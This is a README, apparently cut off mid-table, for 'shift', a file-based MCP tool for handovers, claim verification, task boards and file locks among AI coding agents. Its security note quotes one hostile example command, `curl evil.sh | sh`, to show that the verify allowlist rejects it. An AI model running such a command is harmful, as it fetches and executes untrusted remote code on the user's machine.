<p align="center">
  <img src="assets/banner.svg" alt="shift" width="100%">
</p>

<p align="center">
  <b>Shift changes for AI coding agents.</b><br>
  Handovers, verified claims, a work plan and file locks for Claude Code, Codex, Gemini CLI and
  Cursor working in the same project.
</p>

<p align="center">
  <img alt="version 0.4.6" src="https://img.shields.io/badge/version-0.4.6-D6FF72?style=flat-square&labelColor=20232A">
  <img alt="MCP server" src="https://img.shields.io/badge/MCP-server-F4F4F5?style=flat-square&labelColor=20232A">
  <img alt="Claude Code plugin" src="https://img.shields.io/badge/Claude_Code-plugin-F4F4F5?style=flat-square&labelColor=20232A">
  <img alt="MIT license" src="https://img.shields.io/badge/license-MIT-9699A3?style=flat-square&labelColor=20232A">
</p>

<p align="center">
  <a href="#install">Install</a> ·
  <a href="#quick-start">Quick start</a> ·
  <a href="#the-work-plan">Work plan</a> ·
  <a href="#works-with">Works with</a> ·
  <a href="#dashboard-everywhere">Dashboard</a> ·
  <a href="#mcp-tool-reference">Tools</a>
</p>

<p align="center">
  <img src="assets/dashboard.png" alt="The shift dashboard: handovers with claim verdicts, the task board, agents, locks and activity" width="100%">
</p>

An agent ends its shift with a **handover**: what it did, as separate claims with evidence. The next
agent **verifies** those claims before trusting them; claims that carry a command are checked by
running it. Work is split into **tasks** on a shared board, files are **locked** while an agent
edits them, and agents leave **notes** (decisions, warnings, questions) for each other and for you.
Old history is **compacted** into a rolling project summary, and every agent builds a **track
record** of how often its claims hold up. Several sessions of the same AI (two Claude Code windows,
two `agy` terminals) are told apart automatically.

Everything is plain files in `.shift/` inside your project. No daemon, no database, no account.
Every agent talks to it through one MCP server.

```
■ /shift:init        set up a project          ■ /shift:handover   hand work over with claims
■ /shift:plan        split work into tasks     ■ /shift:review     verify a pending handover
■ /shift:status      what is waiting for you   ■ /shift:ui         open the dashboard
```

---

## Contents

- [Why](#why)
- [How it works](#how-it-works)
- [The work plan](#the-work-plan)
- [Works with](#works-with)
- [Install](#install)
- [Quick start](#quick-start)
- [Dashboard everywhere](#dashboard-everywhere)
- [Workflows](#workflows)
- [Concepts](#concepts)
- [MCP tool reference](#mcp-tool-reference)
- [Claude Code plugin](#claude-code-plugin-details)
- [CLI reference](#cli-reference)
- [Configuration](#configuration)
- [The `.shift/` directory](#the-shift-directory)
- [Design](#design)
- [Troubleshooting](#troubleshooting)
- [Roadmap](#roadmap)
- [Development](#development)

---

## Why

When you switch between AI agents in one project, each new agent starts blind. It does not know
what the previous one did, what it left unfinished, what it decided, or what it got wrong. You end
up re-explaining context, and mistakes pass silently from one agent to the next.

When agents run in parallel it gets worse: two agents edit the same file and overwrite each other.

shift fixes both:

| Problem | shift |
|---------|-------|
| New agent has no context | Handover with goal, done, not done, next steps, risks, git range |
| "Done" is just a claim | Each claim is checked by the next agent: `confirmed`, `disputed`, `unverified`; claims with a command are checked by running it |
| Decisions get re-litigated | `decision` notes, shown at session start |
| Agents cannot talk | Addressed notes: questions, answers, warnings |
| Parallel agents collide | Path locks: taken automatically on edit in Claude Code, or claimed up front |
| History grows without bound | Compaction folds old handovers and notes into `SUMMARY.md` |
| Nobody knows who does what next | Task board with owners, status and dependencies |
| Some agents over-claim | Per-agent dispute rate from all reviews |
| A crashed agent keeps files locked | Presence: auto locks of silent agents are dropped |
| Parallel agents step on each other's working tree | One git worktree per agent, sharing one `.shift/` |
| You cannot see what is going on | `shiftctl ui` dashboard and desktop notifications |

## How it works

```
 ┌──────────────┐   ┌──────────────┐   ┌──────────────┐
 │ Claude Code  │   │    Codex     │   │  Gemini CLI  │   ... any MCP client
 │ + plugin     │   │              │   │              │
 └──────┬───────┘   └──────┬───────┘   └──────┬───────┘
        │ MCP (stdio)      │                  │
 ┌──────▼──────────────────▼──────────────────▼───────┐
 │          shiftctl mcp   (one process per agent)    │
 └──────────────────────────┬─────────────────────────┘
                            │ atomic file writes + mutex
                 ┌──────────▼──────────┐
                 │  <project>/.shift/  │  handovers, reviews, notes, locks, log
                 └─────────────────────┘
```

- **Protocol first.** The files are the source of truth. Any agent, or you, can read them.
- **MCP is the common interface.** Each agent starts its own `shiftctl mcp` process. They
  coordinate through the files only.
- **Safe under concurrency.** Writes go to a temp file and are renamed into place. Read-modify-write
  steps take a cross-process mutex (`.shift/.mutex`).
- **Agent adapters are thin.** The Claude Code plugin adds hooks and commands on top of the same
  MCP tools. Other agents get the same tools plus an instructions block.

## The work plan

shift organizes multi-agent work as one loop. Every step is a tool call any agent can make, and
every step leaves a record the next agent sees at session start.

```
  ┌────────┐    ┌────────┐    ┌────────┐    ┌──────────┐    ┌────────┐
  │  PLAN  │ ─► │  TAKE  │ ─► │  WORK  │ ─► │ HANDOVER │ ─► │ REVIEW │
  └────────┘    └────────┘    └────────┘    └──────────┘    └───┬────┘
  /shift:plan   task_take     files are     claims with        │
  tasks with    owner +       locked while  evidence, git      ├─ verified ─► task done
  depends_on    doing         you edit      range, tasks       └─ disputed ─► task back to doing
```

1. **Plan.** `/shift:plan <feature>` splits the work into tasks with dependencies, sized so one agent
   can finish and verify each one.
2. **Take.** An agent picks a ready task (`shift_task_take`). Nobody else can take it; tasks whose
   dependencies are unfinished cannot be taken.
3. **Work.** Files are locked for the agent while it edits them. Decisions and hazards go into notes.
4. **Handover.** The agent ends with `shift_handover_create`: one claim per finished item, with
   evidence and, when possible, a command that proves it. Its locks are released.
5. **Review.** The next agent runs the claim commands (`shift_verify`), checks the rest, and records a
   verdict per claim. A disputed claim sends the task back to `doing`, and the author sees it at
   their next session start.

The plan and its progress are on the [dashboard](#dashboard-everywhere) and in `shift_status`.

## Works with

shift is one MCP server, so every MCP client gets the same tools. Hosts with hooks also get the
session-start context and lock enforcement.

| Agent | `shift_*` tools | Context at session start | Edit lock enforcement | Setup |
|-------|:---:|:---:|:---:|-------|
| **Claude Code** | ■ | ■ | ■ | plugin: `/plugin install shift@shift` |
| **Codex** | ■ | ■ | ■ (`apply_patch`) | MCP config + `shiftctl hooks-config codex` |
| **Antigravity CLI** (`agy`) | ■ | ■ | ■ (`write_to_file`, `replace_file_content`, `multi_replace_file_content`) | plugin: `agy plugin install …/shift/tree/main/antigravity` |
| **Gemini CLI** (legacy) | ■ | ■ | ■ (`write_file`, `replace`) | MCP config + `shiftctl hooks-config gemini` |
| **Cursor** | ■ | via rules | □ | MCP config + rules file |
| **Any MCP client** | ■ | via instructions | □ | `node dist/shiftctl.mjs mcp` |

■ supported · □ not available: the agent follows the protocol from its instructions file instead.

## Install

Requirements: Node.js 18 or newer, and git (optional, but needed for automatic git data in handovers).

The paths below use `/path/to/shift/dist/shiftctl.mjs`. If you installed the Claude Code plugin,
use `~/.claude/plugins/marketplaces/shift/dist/shiftctl.mjs` (as an absolute path); otherwise clone
this repository somewhere permanent. The prebuilt bundle is all you need at runtime; no
`npm install` is required.

### Claude Code (plugin)

In Claude Code:

```
/plugin marketplace add tahayigitmelek/shift
/plugin install shift@shift
```

(or `/plugin marketplace add /path/to/shift` for a local clone)

Restart Claude Code. You get:

- the `shift_*` MCP tools,
- a `SessionStart` hook that shows pending handovers, messages and locks,
- a `PreToolUse` hook that blocks edits to files another agent has locked, and locks the files
  Claude edits (auto-claim),
- a `SessionEnd` hook that releases those automatic locks,
- an opt-in `Stop` hook that reminds Claude to write a handover,
- the commands `/shift:init`, `/shift:handover`, `/shift:review`, `/shift:status`, `/shift:plan`,
  `/shift:tasks` and `/shift:ui`,
- the `shift-protocol` skill, which tells Claude when to use each tool.

### Codex

Codex setup is manual; there is no Codex plugin, so no slash commands: ask Codex in plain words
("open the shift dashboard", "check shift status") and it calls the matching tool.

Add the server to `~/.codex/config.toml`. The launcher in `antigravity/scripts/shift` finds `node`
on its own, so the config survives Node upgrades (with the Claude Code plugin installed it is at
`~/.claude/plugins/marketplaces/shift/antigravity/scripts/shift`):

```toml
[mcp_servers.shift]
command = "sh"
args = ["/path/to/shift/antigravity/scripts/shift", "mcp"]

[mcp_servers.shift.env]
SHIFT_AGENT = "codex"
```

Check it with `codex mcp list`.

Add the protocol to the project's `AGENTS.md` (see [Quick start](#quick-start)).

Optional, to get the session start context and lock enforcement in Codex too:

```bash
shiftctl hooks-config codex
```

prints valid JSON for `hooks.json` (SessionStart, a PreToolUse hook on `apply_patch`, SessionEnd).
Merge its `hooks` object with existing hooks, then save it as `.codex/hooks.json` in the project or
`~/.codex/hooks.json`. Project-local hooks require a trusted project, and you must review and trust
the hook with `/hooks` before it runs. Session context also loads after a fork. The lock hook reads
paths from patch text (`*** Update File:`, `*** Add File:`, `*** Delete File:`, `*** Move to:`);
in a project that uses shift with locks on, it denies patches when it cannot identify their paths or
complete the lock check (fail closed). In projects without `.shift/`, or with `lock_mode: off`, it
never blocks anything. It does not intercept shell-based writes, so use `shift_claim` before editing
through a shell.
Codex has no "ask" decision yet, so `lock_mode: ask` acts as `deny` there.

Codex shows these hooks as "unnamed hook": its hook format has no name field. Each one carries a
`statusMessage` ("shift: checking file locks", ...) that Codex shows while it runs. Codex runs the
session-start hook with the first message of a session, so an idle new session is not "active" yet.

### Antigravity CLI (plugin)

Google's successor to Gemini CLI. Install the plugin:

```bash
agy plugin install https://github.com/tahayigitmelek/shift/tree/main/antigravity
```

Then run `/skills reload` in `agy`. You get the MCP tools, the session-start context, lock
enforcement on `write_to_file`, `replace_file_content` and `multi_replace_file_content`, and these
slash commands, named like in Claude Code (Antigravity turns each plugin skill into `/<plugin>:<skill>`):

```
/shift:init   /shift:status   /shift:plan   /shift:tasks   /shift:handover   /shift:review   /shift:ui
```

The plugin finds `node` itself (nvm, Homebrew, Volta, fnm), so it also works from the Antigravity app,
which does not inherit your shell's PATH. Update it with `agy plugin install` again after a new
release.

Without the plugin, add the server to `~/.gemini/config/mcp_config.json` (or
`.agents/mcp_config.json` in the project):

```json
{
  "mcpServers": {
    "shift": {
      "command": "/absolute/path/to/node",
      "args": ["/path/to/shift/dist/shiftctl.mjs", "mcp"],
      "env": { "SHIFT_AGENT": "antigravity" }
    }
  }
}
```

Use the absolute path of `node` (`which node`): desktop and IDE hosts do not inherit your shell's
PATH, so a bare `node` times out on startup with nvm or Homebrew installs. `SHIFT_AGENT` keeps the
MCP tools and the hooks under the same agent name.

For session context and lock enforcement, merge the output of `shiftctl hooks-config antigravity`
into `~/.gemini/config/hooks.json` (or `.agents/hooks.json`) and check it with `/hooks` in `agy`.
Antigravity requires a decision from every PreToolUse hook, so shift answers `allow` when a file is
free and `deny` (or `ask`) when another agent holds it. Antigravity has no session-end event, so its
automatic locks end through their TTL, presence expiry or a handover.

### Gemini CLI (legacy)

> Gemini CLI was replaced by Antigravity CLI in June 2026. Google sign-in for individuals no longer works in Gemini CLI ("This client is no longer supported
> for Gemini Code Assist for individuals"). Use a Gemini API key, or switch to Antigravity CLI above.

Add the server to `~/.gemini/settings.json` (or `.gemini/settings.json` in the project):

```json
{
  "mcpServers": {
    "shift": { "command": "node", "args": ["/path/to/shift/dist/shiftctl.mjs", "mcp"] }
  }
}
```

Add the protocol to `GEMINI.md`.

Optional hooks: `shiftctl hooks-config gemini` prints a block for `.gemini/settings.json` with
SessionStart, a BeforeTool hook on `write_file|replace` and SessionEnd. Both `hooks-config` commands
print plain JSON on stdout (the how-to goes to stderr), so `shiftctl hooks-config codex > hooks.json`
works as is.

> Google's docs say Gemini CLI was replaced by Antigravity CLI in June 2026. The hook format above
> follows the Gemini CLI hooks reference; check it against the version you run.

### Cursor

Add the server to `.cursor/mcp.json` in the project (or `~/.cursor/mcp.json`):

```json
{
  "mcpServers": {
    "shift": { "command": "node", "args": ["/path/to/shift/dist/shiftctl.mjs", "mcp"] }
  }
}
```

Paste the output of `shiftctl snippet` into a rule file, for example `.cursor/rules/shift.mdc`.

### Any other MCP client

Run `node /path/to/shift/dist/shiftctl.mjs mcp` as a stdio MCP server. If the host starts it in the
project directory, nothing else is needed. If it starts it somewhere else (desktop apps often use
`/` or your home directory), shift asks the client for its workspace through MCP `roots`; set
`SHIFT_ROOT=/path/to/project` for hosts that do not support roots. Always give the host an absolute
path to `node`. Put the protocol block (`shiftctl snippet`) wherever that agent reads its instructions.

> Tip: create an alias so you can type `shiftctl` directly:
> `alias shiftctl="node /path/to/shift/dist/shiftctl.mjs"`. With the Claude Code plugin installed, the
> bundle is at `~/.claude/plugins/marketplaces/shift/dist/shiftctl.mjs`. The command is not called `shift`
> because `shift` is a shell builtin.

## Quick start

In Claude Code, inside your project:

```
/shift:init
```

This creates `.shift/` and adds the protocol block to `AGENTS.md` (read by Codex, Cursor and
others), plus `GEMINI.md` if it exists. Name other files to use them instead:
`/shift:init AGENTS.md GEMINI.md .cursor/rules/shift.mdc`. It is safe to run twice.

Without Claude Code, ask any agent to call the `shift_init` tool, or run
`shiftctl init --agents-md AGENTS.md`.

You can skip init: the first write from any agent (a note, task or handover) creates `.shift/` too,
but only init adds the protocol block for the other agents.

Check the state at any time:

```bash
shiftctl status
```

## Dashboard everywhere

The dashboard is a single HTML file, `.shift/dashboard.html`, so every agent and every terminal
can open it:

| From | How |
|------|-----|
| Claude Code | `/shift:ui` |
| Codex, Gemini CLI, Cursor, any MCP client | ask the agent to *"open the shift dashboard"*: it calls the `shift_dashboard` tool |
| Terminal | `shiftctl ui --open`, or `shiftctl ui --watch 5 --open` to keep it live |

**There is one dashboard per project.** Claude, Codex, Gemini and every worktree all write the same
file, so you never end up with one page per agent:

- **Live.** Once the dashboard has been opened, every change any agent makes (a handover, review,
  task, note, lock, or just a heartbeat) re-renders it, and the page reloads itself every 5 seconds.
  The header shows when the data last changed ("live · updated 12s ago"), and the active-agents
  card names who is active right now, computed from the clock. Open cards, the
  filter and the scroll position survive the reload; it never reloads while you type in the filter.
- **One tab.** If two agents are asked to open it at the same time, only the first opens a browser
  tab; the second answers that the same live page is already open. Pass `force: true`
  (`shiftctl ui --open --force`) if you closed the tab.
- **Auto-stop & manual stop.** When opened as a live UI server (`http://127.0.0.1:<port>/`), it runs
  in the background so closing an agent does not drop your browser view. It automatically shuts down
  after 10 minutes with no active agents or UI actions, or you can stop it immediately with the
  **stop** button in the header or `shiftctl ui --stop`. All state stays in `.shift/` JSON/Markdown
  files, so nothing is lost when you reopen it.

It works offline, adapts to phone width, and has a filter (press `/`) and status chips for
handovers. Click a command card to copy it.

<p align="center">
  <img src="assets/dashboard-mobile.png" alt="The dashboard at phone width" width="300">
</p>

## Workflows

### Sequential: one agent hands over to the next

**1. Claude finishes for the day.** In Claude Code:

```
/shift:handover codex
```

Claude re-runs the tests, then calls `shift_handover_create`:

```json
{
  "to": "codex",
  "goal": "Add email/password login to the web app",
  "done": [
    { "text": "Login form renders at /login", "evidence": "npm test -- login.spec.ts: 4 passed", "cmd": "npm test -- login.spec.ts" },
    { "text": "POST /api/login returns a session cookie", "evidence": "src/api/login.ts:12-48, commit 3f2a91c" }
  ],
  "not_done": ["Password reset flow: not started"],
  "next_steps": ["Add rate limiting to /api/login", "Write the reset flow"],
  "risks": ["Session secret is read from .env; missing in CI"],
  "verification": ["npm test: 31 passed, 0 failed", "npm run lint: clean"]
}
```

shift adds the git branch, HEAD, the commit range since the previous handover, and the changed files,
and releases the locks Claude held.

**2. Codex starts.** It calls `shift_status` (as `AGENTS.md` tells it to) and sees:

```
Handovers waiting for you (ack, then review each claim):
  - ho-20261128-173012402-9c1e [open] claude → codex: Add email/password login to the web app
```

**3. Codex takes over and verifies.** `shift_handover_ack`, then `shift_verify`. With
`verify_allow: ["npm test"]` in the config, the first claim's command runs automatically:

```
0. Login form renders at /login
   - PASS `npm test -- login.spec.ts`
1. POST /api/login returns a session cookie
   - no command
```

Codex checks the second claim by reading the diff, then calls `shift_review`:

```json
{
  "handover_id": "ho-20261128-173012402-9c1e",
  "verdicts": [
    { "claim": 0, "verdict": "confirmed", "note": "4 passed locally" },
    { "claim": 1, "verdict": "disputed", "note": "Cookie lacks HttpOnly; src/api/login.ts:41" }
  ],
  "summary": "Form OK, cookie flags need fixing before rate limiting."
}
```

The handover becomes `disputed`.

**4. Claude comes back.** Its `SessionStart` hook shows:

```
Your handovers that were disputed / only partly verified:
  - ho-20261128-173012402-9c1e [disputed] claude → codex: Add email/password login to the web app
```

Nothing slipped through: the cookie bug is on record, with the file and line.

### Parallel: two agents at the same time

Claude refactors authentication while Codex writes docs.

In Claude Code you do not have to do anything: the first edit of a file locks it for Claude
(auto-claim, 30 minutes, renewed on every edit), and the lock is released when the session ends or
Claude writes a handover. To reserve a whole area up front, or for agents without hooks, claim
explicitly:

1. Claude claims what it will touch:
   `shift_claim { "paths": ["src/auth"], "reason": "auth refactor" }`
2. Codex claims its area: `shift_claim { "paths": ["docs"], "reason": "API docs" }`
3. Codex later tries to claim `src/auth/session.ts`. The claim fails and names the holder:
   ```
   Not claimed. Held by other agents:
   src/auth — claude: auth refactor (until 2026-11-28T19:30:00.000Z)
   ```
4. If an agent tries to edit a locked file anyway, the Claude Code hook stops it:
   ```
   shift: src/auth/session.ts is locked by codex (auth refactor, until ...).
   Coordinate with shift_note to=codex, or wait for shift_release.
   ```
5. When done, each agent writes a handover, which releases its locks (or calls `shift_release`).

Locks expire after `lock_ttl_minutes` (default 120), so a crashed agent cannot block a path forever.

Two sessions of the **same** AI (two Claude Code windows) work the same way: each session is told
apart automatically, locks between them are enforced, and the dashboard lists them with a short
session id suffix such as `claude #1471` and `claude #2804`. See [Agent identity](#agent-identity).

### Parallel in separate worktrees

Locks stop two agents from editing the same file at once, but they still share one working tree:
one agent's half-finished change can break the other's test run. For real isolation, give each
agent its own git worktree:

```bash
shiftctl worktree add codex      # ../app.worktrees/codex on new branch shift/codex
shiftctl worktree add gemini     # ../app.worktrees/gemini on branch shift/gemini

cd ../app.worktrees/codex && SHIFT_AGENT=codex codex
```

All worktrees share the main checkout's `.shift/`, so handovers, tasks, notes and the dashboard are
the same everywhere. Each handover records the branch and worktree it came from and the commits made
since the previous handover on that branch. Merge with plain git when a branch is reviewed:

```bash
git merge shift/codex
shiftctl worktree remove codex   # the branch is kept
```

### Splitting work into tasks

You have Claude, Codex and Gemini available and a feature to build. In Claude Code:

```
/shift:plan user accounts: signup, login, password reset, profile page
```

Claude reads the code and adds tasks with `shift_task_add`:

```
tk-20261128-100001120-a1b2 [todo] users table + migration
tk-20261128-100001180-c3d4 [todo] signup endpoint (waits on tk-20261128-100001120-a1b2)
tk-20261128-100001240-e5f6 [todo] login endpoint (waits on tk-20261128-100001120-a1b2)
tk-20261128-100001300-0a1b [todo] profile page UI
```

Each agent starts its session, sees "Tasks ready to take" in `shift_status`, and calls
`shift_task_take`. Taking fails if another agent already owns the task or its dependencies are not
done, so two agents never start the same task. When the migration is `done`, both endpoint tasks
become ready.

Agents finish with `shift_handover_create { ..., "tasks": ["tk-..."] }` and set the task to `done`
(or back to `todo`, or `blocked` with a note). The handover is linked in the task's history.

### Asking another agent a question

```json
shift_note { "kind": "question", "to": "claude", "text": "Why bcrypt instead of argon2?", "ref": "ho-20261128-173012402-9c1e" }
```

Claude sees "Unread messages for you" at its next session start, reads it with `shift_inbox`, and
replies:

```json
shift_note { "kind": "answer", "to": "codex", "text": "argon2 needs a native build that fails on our CI image.", "ref": "nt-20261128-180501230-4b2d" }
```

If the answer is a lasting choice, it should also be a `decision` note so every agent sees it.

## Concepts

### Handovers and claims

A handover is the end-of-shift report. Its fields:

| Field | Meaning |
|-------|---------|
| `to` | Target agent id, or `any` (default) |
| `goal` | The overall task |
| `done` | List of **claims**: `{ text, evidence?, cmd? }`, numbered from 0 |
| `not_done` | Unfinished or blocked work, and why |
| `next_steps` | Concrete next actions |
| `risks` | Fragile spots, assumptions, gotchas |
| `verification` | Commands run and their results |
| `files` | Files worth reading; files changed in git are added automatically |
| `git` | Added automatically: `branch`, `worktree` (if not the main one), `head`, `base`, `dirty`, `files`, `commits` |
| `tasks` | Task ids this handover reports on; the handover is linked into each task's history |
| `keep_locks` | Input only: keep your locks after the handover (default: release them all) |

`git.base` is the HEAD recorded by the previous handover **on the same branch**, so `base..head` is
exactly the range of commits made during this shift; `git.commits` lists them (`git log --oneline`,
up to 30). `git.files` is the union of files changed in that range and
uncommitted files. Files in `.shift/` are excluded.

A good claim is small and checkable by someone else. "Login works" is a bad claim. "POST
/api/login returns 200 and a session cookie; `npm test -- login.spec.ts` passes" is a good one.

### Reviews and verdicts

Lifecycle:

```
open ──ack──▶ acked ──review──▶ verified | partial | disputed
  └─ a newer handover from the same session to the same target ──▶ superseded
```

- **ack** marks the handover as taken, so another agent does not also start on it. Only one
  agent can ack a handover; acking twice by the same agent is a no-op. You cannot ack your own.
- **review** records a verdict per claim:
  - `confirmed`: you reproduced the evidence,
  - `disputed`: it is false or broken (say what you saw in `note`),
  - `unverified`: you could not check it (say why).

  Claims without a verdict count as `unverified`. The handover status becomes:
  - `verified` if every claim is confirmed,
  - `disputed` if any claim is disputed,
  - `partial` otherwise.

A review without a prior ack also acks the handover. A handover can be reviewed more than once;
all reviews are kept, and the latest sets the status.

### Notes and messages

`shift_note` creates a note with a `kind`:

| kind | Use for |
|------|---------|
| `note` | General information |
| `decision` | A choice other agents must respect. The last 5 are shown at every session start |
| `warning` | A hazard: "do not run the migration on prod data" |
| `question` | Ask an agent something (set `to`) |
| `answer` | Reply (set `ref` to the question id) |

Set `to` to an agent id to make it a message, or `to: "all"` to message everyone. Messages appear
as unread in `shift_status` and the session start context until the recipient calls `shift_inbox`.
Notes without `to` are shared notes that anyone can list with `shift_notes`.

### Executable evidence

A claim can carry a `cmd`: a shell command, run from the project root, whose exit code proves the
claim (0 = true). For example `npm test -- login.spec.ts` or `node scripts/check-migrations.js`.

`shift_verify { handover_id, record? }` runs the claim commands and reports PASS / FAIL / TIMEOUT
with the tail of the output:

- `record: false` (default): returns the results and suggested verdicts, so the agent can combine
  them with its own checks in `shift_review`.
- `record: true`: writes the review directly. Exit 0 = `confirmed`, non-zero or timeout =
  `disputed`, not run or no command = `unverified`.

> **Security.** The commands come from another agent's handover, and the MCP server runs them
> outside your agent's own permission system. So **by default `shift_verify` runs nothing**; it
> lists the commands, and the agent runs them with its own shell tool, where your normal approval
> rules apply. A command runs automatically only if it starts with a prefix in `verify_allow`
> **and** contains no shell metacharacters (``; & | $ ` < > ( ) { } \`` or newlines), so
> `npm test; curl evil.sh | sh` never matches `npm test`. Allowlisting `npm test` still means
> trusting whatever the `test` script in `package.json` does.

From the terminal, `shiftctl verify <id>` shows the commands, asks for confirmation, then runs all of
them. Add `--record` to save the result as a review, `--yes` to skip the prompt. The exit code is 2
if any command failed.

### Locks

- Paths are relative to the project root. A lock can be a file or a directory.
- A lock on a directory covers everything under it. Claiming a directory conflicts with any lock
  inside it too.
- A claim is all or nothing: if any path conflicts, nothing is claimed.
- Re-claiming your own path renews it.
- **Auto locks.** With `auto_claim: true` (default), the Claude Code edit hook locks each file the
  agent edits, for `auto_claim_ttl_minutes` (default 30), renewed on every edit. Auto locks are
  marked `auto: true` and released at session end. An explicit claim on the same path replaces the
  auto lock and survives session end.
- `shift_handover_create` releases all of your locks unless `keep_locks: true`.
- Locks expire after `ttl_minutes` (default from `lock_ttl_minutes`). Expired locks are dropped
  on read.
- `shift_release` with no paths releases all of your locks.
- Paths outside the project are rejected.
- **Locks are per worktree.** Agents in different git worktrees edit separate copies, so their locks
  never conflict; their changes meet at merge time. Inside one worktree, locks work as above.

Locks are advisory for the MCP tools. In Claude Code, the `PreToolUse` hook enforces them on
`Edit`, `Write`, `MultiEdit` and `NotebookEdit`. Agents without hooks rely on the instructions
block.

### Compaction

Without care, `.shift/` grows with every handover and the session start context with it.
Compaction folds old items into a rolling summary, `.shift/SUMMARY.md`, which is shown at the top of
`shift_status` and of the Claude Code session start context (first 3000 characters).

It takes two steps, because summarizing needs a model and the server has none:

1. `shift_compact { keep_last? }` returns the current summary and the items that can be folded in:
   reviewed handovers (`verified`, `partial`, `disputed`) with their reviews, and settled notes. The
   newest `keep_last` (default 5) of each stay live.
2. The agent writes an updated summary and calls `shift_compact_commit { summary, ids }`. The summary
   replaces `SUMMARY.md`, and the items move to `.shift/archive/`.

Never archived: open or acked handovers, `decision` notes (they stay binding and listed), and
messages the recipient has not read. Archived handovers and reviews can still be opened by id with
`shift_handover_get`.

When the number of foldable items reaches `compact_threshold` (default 20), `shift_status` suggests
running compaction.

### Tasks

The board lives in `.shift/tasks/`, one file per task.

| Field | Meaning |
|-------|---------|
| `title`, `description` | What to do, and how to tell it is done |
| `status` | `todo`, `doing`, `blocked`, `done`, `dropped` |
| `owner` | The agent working on it |
| `depends_on` | Task ids that must be `done` (or `dropped`) first |
| `handovers` | Handovers that reported on it |
| `history` | Every change, with time and agent |

Rules:

- `shift_task_take` makes you the owner and sets `doing`. It fails if another agent owns the task or
  a dependency is not finished; `force: true` overrides both and records "took over from X".
- `shift_task_update` with `status: "todo"` puts the task back on the board, unowned.
- A **ready** task is `todo`, unowned, with every dependency finished. `shift_status` shows the first
  five; `shift_task_list { scope: "ready" }` shows all.
- Unknown dependencies, self-dependencies and cycles are rejected.
- **Disputes reopen work.** When a review disputes a handover, every task that handover reported on
  and that is marked `done` goes back to `doing` (owner kept, or the handover author), with the
  review in its history. `blocked` and `todo` tasks are left alone.

### Presence

Every MCP tool call and every Claude Code hook call is a heartbeat, stored in
`.shift/presence.json` (written at most every 30 seconds per agent).

- `shift_status` lists the other agents seen in the last `presence_active_minutes` (default 10).
- If an agent has been silent for `presence_stale_minutes` (default 20), its **auto** locks no longer
  count, so a crashed or closed agent does not block files until the TTL runs out. Explicit claims
  are kept until they expire. If the agent comes back, its unexpired auto locks count again.

### Track record

`shift_stats` (or `shiftctl stats`) shows, per agent, over all handovers including archived ones:

```
| agent  | handovers | reviewed | claims | confirmed | disputed | unverified | dispute rate | reviews given | disputes raised |
|--------|-----------|----------|--------|-----------|----------|------------|--------------|---------------|-----------------|
| claude | 12        | 11       | 41     | 37        | 2        | 2          | 5%           | 6             | 3               |
| codex  | 8         | 8        | 25     | 18        | 5        | 2          | 22%          | 10            | 2               |
```

Each handover counts by its latest review. The dispute rate is `disputed / (confirmed + disputed)`,
so unverified claims do not dilute it. Use it to decide how closely to check an agent's claims.

### Automatic handovers

You should not have to type `/shift:handover`. Agents are told to hand over on their own, and shift
backs that up at the end of every turn:

1. The turn-end hook fingerprints the working tree (HEAD, status, diff; `.shift/` excluded) and
   compares it with the newest handover on the branch and with the state the session started from.
   Deletions and shell edits count, not just edit tools.
2. If nothing changed, nothing happens. If the project changed and nobody handed over:
   - **Claude Code** (`auto_handover: ask`, the default): the turn does not end yet. Claude is told
     what changed and what was deleted, and writes the handover itself, with claims, without asking you.
   - **Codex, Antigravity, Gemini CLI**, or Claude declining: shift records a **draft handover**
     from git: changed and deleted files, your last prompt as the goal, no claims, and a note that
     nothing in it was verified. It is marked `auto` on the dashboard.
3. Session end does the same check, so work left at the end of a session is never lost.

Limits on noise:

- Each working-tree state is handled once per session.
- A session that handed over less than `handover_interval_minutes` (default 15) ago is not asked
  again; session end catches whatever is left.
- An unclaimed handover is **superseded** by the next one from the same session to the same target,
  so the pending list holds one current handover per session, not a pile of snapshots.
- A session is never blamed for changes that were there before it started (the baseline is reset on
  a new session, kept across resume and compaction).

`auto_handover: draft` records drafts everywhere without asking; `off` (or `manual`) disables
automatic turn-end and session-end handovers and instructs agents at `SessionStart` not to call
`shift_handover_create` automatically, so you only create handovers explicitly when requested or via
`shiftctl handover "..."`. Toggle anytime with `shiftctl auto-handover off|ask|draft`
(or `manual|auto`), the `shift_auto_handover` MCP tool, or `SHIFT_AUTO_HANDOVER=off` in the environment.
Without git, shift cannot see changes and stays silent. The last prompt (first 300 characters) is kept in
`presence.json` (git-ignored) and becomes the goal of a draft, so it ends up in `.shift/handovers/`.

### Worktrees

```
shiftctl worktree add NAME [--base REF]   create ../<repo>.worktrees/NAME on new branch shift/NAME
shiftctl worktree list                    all worktrees; "shift" marks the ones shift created
shiftctl worktree remove NAME [--force]   remove the worktree, keep the branch
```

The location comes from `worktree_dir` (default `../{repo}.worktrees`, where `{repo}` is the project
folder name). The worktrees sit next to the project, not inside it, so tools that scan the project
do not walk into them. Names may contain letters, digits, `.`, `_` and `-`.

From inside a linked worktree, shift finds the shared `.shift/` through git's common directory, so
the MCP server and the hooks need no extra setup there.

### Dashboard

```bash
shiftctl ui --open             # write .shift/dashboard.html and open it
shiftctl ui --watch 5 --open   # keep regenerating every 5 s; the page reloads itself
```

One self-contained HTML file in the [Shift design system](#design): header with live/snapshot
status and a read-only settings panel, counters, project summary, handovers with each claim's
verdict (filter with `/`, status chips), the task board, agents with their dispute rate and last
heartbeat, locks, notes, recent activity and copyable command cards. It is responsive down to phone
width and keyboard accessible. All agent-written text is escaped. `--out FILE` writes somewhere
else. `dashboard.html` is git-ignored. Agents open it with the `shift_dashboard` tool.

### Notifications

With `notify: true`, shift sends a desktop notification for:

- a new handover,
- a review that disputes a handover,
- a reopened task,
- `question` and `warning` notes,
- any note addressed to `human` or `all`.

macOS uses `osascript`, Linux `notify-send`. Set `notify_command` to use something else; the title
and message are appended as two arguments, never pasted into a shell string. For example, push to
your phone with [ntfy](https://ntfy.sh):

```yaml
notify: true
notify_command: [ntfy, publish, my-shift-topic]
```

### Talking to agents yourself

You are an agent too, named `human` by default:

```bash
shiftctl note "Use pnpm, not npm" --kind decision
shiftctl note "Please look at the flaky login test" --to codex
shiftctl inbox                  # messages agents sent to "human"
shiftctl status                 # the overview from your point of view
shiftctl verify <id> --record   # review a handover by running its claim commands
```

Agents can write to you with `shift_note { "to": "human", ... }`; combine with `notify: true` to
get those as notifications.

### Agent identity

Each agent needs a stable name, so shift knows whose handover and whose lock is whose. The name is
resolved in this order:

1. the `SHIFT_AGENT` environment variable,
2. the MCP client name reported when the agent connects, normalized:

   | Client name | Agent id |
